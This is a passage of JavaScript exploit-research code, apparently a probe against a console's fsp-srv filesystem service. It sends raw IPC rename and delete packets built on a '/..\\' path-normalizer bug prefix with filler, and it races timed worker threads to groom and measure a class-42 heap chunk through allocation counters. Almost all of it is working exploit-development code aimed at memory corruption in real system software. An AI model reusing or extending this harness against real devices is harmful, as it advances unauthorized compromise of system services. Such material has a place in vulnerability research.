        rows.push({arm: arm.name, kind: arm.kind, rep,
            base, peak: released, after: peak, settled,
            charge: counterDelta(released, peak),
            page: counterDelta(base, released),
            tail: counterDelta(peak, settled),
            opened: page.objects.length, failures: page.failures,
            waited, joined, replies});
    }

    return rows;
}

async function runArm(arm, resources) {
    const {mount, signalPage, prepared, readerSession, pktBuf, scheduling} = resources;
    const rows = [];

    for (let rep = 0; rep < REPS; rep++) {
        clearSignalPage(signalPage);
        await waitMs(SETTLE_MS);

        const base = readCounters(readerSession, pktBuf);

        if (!base) {
            rows.push({arm: arm.name, rep, error: "counters-unavailable"});
            continue;
        }

        const senders = prepared.slice(0, arm.workers);

        senders.forEach(sender => {
            if (arm.kind !== "none") {
                buildPathPacket(sender.packet, arm.kind,
                                sender.guard.source, sender.guard.destination);
            }
        });

        /*
         * A fresh session per send, created before the baseline read so its own
         * cost stays outside the window, and closed once the reply has been read.
         */
        const handles = senders.map(() => cloneObject(mount.handle, mount.objId));
        const active = senders.map((sender, index) =>
            launchGuard(sender, handles[index], scheduling));

        const waited = [];

        for (const sender of senders) {
            waited.push(await waitForDone(sender.done));
        }

        const peak = readCounters(readerSession, pktBuf);

        const replies = senders.map((sender, index) => {
            const reply = cmifReply(sender.packet);
            const commandOffset = arm.kind === "rename" ? 0x28n : 0x18n;

            return {result: Number(reply.result) >>> 0,
                command: Number(read32(sender.packet + commandOffset)) >>> 0,
                steps: frameSteps(sender.frame),
                worker: active[index]?.rc ?? -1};
        });

        /*
         * Join before the next repetition clears the signal page. A worker left in
         * flight would otherwise set its completion byte after the clear, and the
         * next repetition would read that stale byte and inspect a packet with no
         * reply yet.
         */
        const joined = active.map(worker => waitRawThread(worker.handle, 1000000000n));

        handles.forEach(handle => {
            if (handle) {
                closeHandle(handle);
            }
        });

        await waitMs(SETTLE_MS);

        const after = readCounters(readerSession, pktBuf);

        rows.push({arm: arm.name, kind: arm.kind, rep, base, peak, after,
            charge: counterDelta(base, peak),
            restore: counterDelta(peak, after),
            total: counterDelta(base, after),
            waited, joined, replies});
    }

    return rows;
}

export async function run() {
    await log("===========================");
    await log("Guard dose probe (class 42)");
    await log("===========================");

    const tracker = beginAllocationTracking();

    if (!tracker) {
        await log("FATAL: could not initialize allocation tracking.");
        return;
    }

    const scheduling = borrowThreadScheduling();

    if (!scheduling) {
        await log("FATAL: could not borrow raw thread scheduling.");
        return;
    }

    const mount = getMountHandle("save");

    if (!mount) {
        await log("FATAL: save mount unavailable.");
        return;
    }

    const readerSession = openFspSession();

    if (!readerSession) {
        await log("FATAL: could not open fsp-srv session.");
        return;
    }

    const pktBuf = allocPage(0x2000);
    const signalPage = makeSignalPage();
    const guards = [];

    /*
     * Each guard gets its own session handle to the same IFileSystem, so two sends
     * do not serialise on one session.
     */
    for (let index = 0; index < GUARD_SESSIONS; index++) {
        const handle = cloneObject(mount.handle, mount.objId);

        if (!handle) {
            await log("FATAL: could not clone the save filesystem for guard " + index + ".");
            closeHandle(readerSession);
            return;
        }

        guards.push({index, handle, source: allocPage(PATH_BYTES + 0x100),
            destination: allocPage(PATH_BYTES + 0x100)});
    }

    const openHandle = guards[0].handle;
    const previous = ipcDeleteDirectoryRecursively(openHandle, SCRATCH_DIR);

    await log("startup cleanup: " + hex(previous));
    await log("entry counters: " + (readCounters(readerSession, pktBuf) || []).map(hex).join(","));

    const created = ipcCreateDirectory(openHandle, SCRATCH_DIR);

    if (created !== 0) {
        await log("FATAL: could not create the scratch directory, result " + hex(created) + ".");
        guards.forEach(guard => closeHandle(guard.handle));
        closeHandle(readerSession);
        return;
    }

    guards.forEach(guard => {
        const base = normalizedPath(SCRATCH_DIR + "/absent" + guard.index, PATH_CHARS);

        writeStr(guard.source, base);
        writeStr(guard.destination, base.slice(0, -1) + "C");
    });

    /*
     * The trigger shape: the bug prefix, then filler, then a NUL. T75.1 places the
     * 0x301 normalizer buffer in the `..\\` branch only, so this is the smallest
     * request that should allocate a class-42 chunk at all.
     */
    const fragments = {};

    [0x301, 0x800].forEach(size => {
        const buffer = allocPage(size + 0x100);

        writeStr(buffer, "/..\\" + "B".repeat(size - 5));
        fragments[size] = buffer;
    });

    const prepared = guards.map(guard => prepareGuard(guard, signalPage));
    const commitWorker = prepareCommitWorker(signalPage);
    const triggerPacket = allocPage(0x2000);
    const triggerSource = allocPage(TRIGGER_PATH_BYTES + 0x100);

    writeStr(triggerSource, "/..\\" + "B".repeat(TRIGGER_PATH_BYTES - 6));

    const waveWorkers = {
        commit: prepareWaveWorker([
            waveWait(signalPage, GATE_COMMIT_RELEASE),
            waveSignal(signalPage, GATE_COMMIT_LAUNCHED),
            waveSend(commitWorker.packet),
            waveDone(signalPage, DONE_COMMIT)
        ], 2, commitWorker.packet),
        guard0: prepareWaveWorker([
            waveWait(signalPage, GATE_GROUP_RELEASED),
            waveSleep(GUARD_DELAY_0_NS),
            waveSend(prepared[0].packet),
            waveDone(signalPage, DONE_GUARD0)
        ], 2, prepared[0].packet),
        guard1: prepareWaveWorker([
            waveWait(signalPage, GATE_GROUP_RELEASED),
            waveSleep(GUARD_DELAY_1_NS),
            waveSend(prepared[1].packet),
            waveDone(signalPage, DONE_GUARD1)
        ], 2, prepared[1].packet),
        trigger: prepareWaveWorker([
            waveSignal(signalPage, GATE_COMMIT_RELEASE),
            waveWait(signalPage, GATE_COMMIT_LAUNCHED),
            waveSleep(RELEASE_LEAD_NS),
            waveSignal(signalPage, GATE_GROUP_RELEASED),
            waveSleep(TRIGGER_DELAY_NS),
            waveSend(triggerPacket),
            waveDone(signalPage, DONE_TRIGGER)
        ], 5, triggerPacket)
    };

    await log("scheduling priority=" + scheduling.priority + " core=" + scheduling.core +
              " paths=" + PATH_CHARS + " bytes, scratch=" + SCRATCH_DIR);
    prepared.forEach(item => log("guard " + item.guard.index +
        " handle=" + hex(item.guard.handle) + " packet=" + hex(item.packet) +
        " frame=" + hex(item.frame)));

    const rows = [];

    for (const arm of ARMS) {
        const inline = arm.kind === "storage" || arm.kind === "frag" || arm.kind === "commit";
        let armRows;

        if (arm.kind === "wave4") {
            armRows = await runFourWorkerArm(arm,
                                             {mount, signalPage, prepared, readerSession, pktBuf, scheduling,
                                                 waveWorkers, triggerPacket, triggerSource});
        } else if (arm.kind === "locked") {
            armRows = await runLockedArm(arm,
                                         {mount, signalPage, prepared, readerSession, pktBuf, scheduling, commitWorker});
        } else if (arm.kind === "forkguard") {
            armRows = await runForkGuardArm(arm, {mount, prepared, readerSession, pktBuf});
        } else if (arm.kind === "dirty") {
            armRows = await runDirtyArm(arm, {mount, readerSession, pktBuf});
        } else if (arm.kind === "pageres") {
            armRows = await runPageArm(arm,
                                       {mount, signalPage, prepared, readerSession, pktBuf, scheduling});
        } else if (inline) {
            armRows = await runInlineArm(arm, {mount, readerSession, pktBuf, fragments});
        } else {
            armRows = await runArm(arm,
                                   {mount, signalPage, prepared, readerSession, pktBuf, scheduling});
        }

        armRows.forEach(row => rows.push(row));
    }

    await log("-----");

    for (const row of rows) {
        if (row.error) {
            if (row.wave) {
                await log(row.arm + " rep " + row.rep +
                      " guards=" + row.guards +
                      " trigger=" + hex(row.triggerResult) + "/w" + row.triggerWaited +
                      " commit=" + hex(row.commitResult) +
                      " charge=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail) +
                      " reply=" + (row.replies.map(reply =>
                    hex(reply.result)).join(",") || "-"));
                continue;
            }

            if (row.page && row.commitWaited !== undefined) {
                await log(row.arm + " rep " + row.rep +
                      " guards=" + row.opened +
                      " commit=" + hex(row.commitReply) + "/w" + row.commitWaited +
                      " charge=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail) +
                      " waited=" + (row.waited.join("/") || "-") +
                      " reply=" + (row.replies.map(reply =>
                    hex(reply.result) + "/s" + reply.steps).join(",") || "-"));
                continue;
            }

            if (row.page) {
                await log(row.arm + " rep " + row.rep +
                      " opened=" + row.opened + "/" + PAGE_OBJECTS + "f" + row.failures +
                      " page=" + formatDeltas(row.page) +
                      " guards=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail) +
                      " waited=" + (row.waited.join("/") || "-") +
                      " reply=" + row.replies.map(reply => hex(reply.result) +
                          "/s" + reply.steps).join(","));
                continue;
            }

            await log(row.arm + " rep " + row.rep + ": " + row.error);
            continue;
        }

        const replies = row.replies.map(reply => {
            const label = reply.result === reply.command
                ? hex(reply.result) + "(no-reply)"
                : hex(reply.result) + (reply.result === PATH_ABSENT ? "" : "(unexpected)");

            return label + "/s" + reply.steps;
        }).join(",");

        if (row.writes) {
            await log(row.arm + " rep " + row.rep +
                      " writes=" + row.writes + "f" + row.failed +
                      " commit=" + hex(row.committed) +
                      " writes-delta=" + formatDeltas(row.page) +
                      " commit-delta=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail));
            continue;
        }

        if (row.wave) {
            await log(row.arm + " rep " + row.rep +
                      " guards=" + row.guards +
                      " trigger=" + hex(row.triggerResult) + "/w" + row.triggerWaited +
                      " commit=" + hex(row.commitResult) +
                      " charge=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail) +
                      " reply=" + (row.replies.map(reply =>
                hex(reply.result)).join(",") || "-"));
            continue;
        }

        if (row.page && row.commitWaited !== undefined) {
            await log(row.arm + " rep " + row.rep +
                      " guards=" + row.opened +
                      " commit=" + hex(row.commitReply) + "/w" + row.commitWaited +
                      " charge=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail) +
                      " waited=" + (row.waited.join("/") || "-") +
                      " reply=" + (row.replies.map(reply =>
                hex(reply.result) + "/s" + reply.steps).join(",") || "-"));
            continue;
        }

        if (row.page) {
            await log(row.arm + " rep " + row.rep +
                      " opened=" + row.opened + "/" + PAGE_OBJECTS + "f" + row.failures +
                      " page=" + formatDeltas(row.page) +
                      " guards=" + formatDeltas(row.charge) +
                      " tail=" + formatDeltas(row.tail) +
                      " waited=" + (row.waited.join("/") || "-") +
                      " reply=" + row.replies.map(reply => hex(reply.result) +
                          "/s" + reply.steps).join(","));
            continue;
        }

        await log(row.arm + " rep " + row.rep +
                  " waited=" + (row.waited.join("/") || "-") +
                  " joined=" + (row.joined.map(value => value ? "1" : "0").join("") || "-") +
                  " charge=" + formatDeltas(row.charge) +
                  " restore=" + formatDeltas(row.restore) +
                  " total=" + formatDeltas(row.total) +
                  (replies ? " reply=" + replies : ""));
    }

    await log("-----");

    for (const arm of ARMS) {
        const armRows = rows.filter(row => row.arm === arm.name && !row.error);

        if (!armRows.length) {
            await log(arm.name + ": no sample");
            continue;
        }

        const moved = new Set();

        armRows.forEach(row => row.charge.forEach(item => moved.add(item.index)));

        if (!moved.size) {
            await log(arm.name + ": no counter moved during the window");
            continue;
        }

        await log(arm.name + ": counters moved: " +
                  [...moved].sort((left, right) => left - right).join(","));
    }

    const removed = ipcDeleteDirectoryRecursively(openHandle, SCRATCH_DIR);
    const committed = ipcCommit(openHandle);

    if (removed !== 0 || committed !== 0) {
        await log("WARNING: scratch cleanup reported " + hex(removed) + "/" + hex(committed) + ".");
    }

    guards.forEach(guard => closeHandle(guard.handle));
    closeHandle(readerSession);
    freeTrackedAllocations(tracker);
    endAllocationTracking(tracker);
    await log("Cleanup complete.");
}
